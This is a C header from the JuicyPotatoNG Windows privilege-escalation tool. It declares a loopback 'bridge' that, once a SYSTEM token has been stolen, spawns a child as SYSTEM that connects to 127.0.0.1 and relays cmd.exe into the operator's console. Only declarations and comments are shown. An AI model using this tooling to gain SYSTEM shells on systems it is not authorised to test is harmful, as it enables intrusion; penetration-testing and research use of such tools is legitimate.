#pragma once
#include "Windows.h"

/*
 * Loopback bridge for JuicyPotatoNG.
 *
 * Purpose: after the potato trigger steals a SYSTEM token, the classic launch
 * paths put a window on a desktop that the operator may not be able to see
 * (session 0 / non-interactive service context), and CreateProcessAsUser only
 * works when SeAssignPrimaryToken is held. The bridge instead spawns a small
 * child *as SYSTEM* that connects back to 127.0.0.1 and relays an interactive
 * program (default cmd.exe) straight into the operator's current console.
 *
 *   console <-> listener socket <-> bridge child <-> pipes <-> program
 *
 * It is loopback-only and needs no desktop access, mirroring the bridge mode of
 * decoder-it/TokenStealer.
 */

/* Global bridge configuration (defined in Bridge.cpp).
 *   g_BridgeMode    - this process was started as the bridge child (--bridge)
 *   g_UseBridge     - the operator requested a loopback shell (-i / -w)
 *   g_BridgePort    - loopback TCP port (default 4444)
 *   g_BridgeProgram - program the child runs under the stolen token
 *   g_BridgeArgs    - optional raw argument string for that program
 */
extern BOOL     g_BridgeMode;
extern BOOL     g_UseBridge;
extern int      g_BridgePort;
extern wchar_t  g_BridgeProgram[1024];
extern wchar_t  g_BridgeArgs[2048];

/* Child side: connect back to 127.0.0.1:g_BridgePort, run g_BridgeProgram on
 * pipes and relay until either side closes. Returns when the shell ends. */
void BridgeRunClient(void);

/* Parent side: bind 127.0.0.1:port and arm the relay thread.
 * Returns TRUE on success. */
BOOL BridgeStartListener(int port);

/* Parent side: block until the relay thread exits (shell closed / timeout). */
void BridgeWaitForShell(void);

/* Parent side: tear the listener down (e.g. when the payload failed to start). */
void BridgeStopListener(void);
